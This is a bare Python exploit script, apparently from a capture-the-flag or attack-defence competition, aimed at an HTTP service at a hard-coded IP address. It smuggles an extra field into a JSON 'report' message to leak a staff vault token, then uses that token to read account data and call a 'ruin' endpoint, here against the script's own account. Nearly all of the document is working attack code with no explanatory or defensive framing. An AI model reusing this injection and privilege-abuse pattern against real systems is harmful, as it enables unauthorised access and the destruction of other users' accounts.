import json, urllib.request, urllib.error
BASE="http://34.14.161.157:8082"
import os
TOK=os.environ.get("TEAM_TOKEN","")
def req(path, method="GET", body=None, headers=None):
    h={"X-Team-Token":TOK}
    if headers: h.update(headers)
    data=None
    if body is not None:
        data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=h)
    try:
        with urllib.request.urlopen(r,timeout=15) as resp: return resp.status, resp.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e: return e.code, e.read().decode("utf-8","replace")

def vault():
    s,b=req("/api/report","POST",{"message":'x", "visibility":"internal'})
    return json.loads(b)["staff"]["vault"]

v=vault(); s,b=req("/api/vault/me",headers={"X-Vault":v}); me=json.loads(b); myid=me["id"]; print("me:", me["id"], me["name"], "count", me["count"], "solved", me["solved"])
# try self-ruin
s,b=req("/api/vault/ruin","POST",{"target":myid},headers={"X-Vault":v})
print("SELF RUIN", s, b[:1200])
me2=json.loads(req("/api/vault/me",headers={"X-Vault":vault()})[1]); print("me after:", json.dumps(me2)[:600])
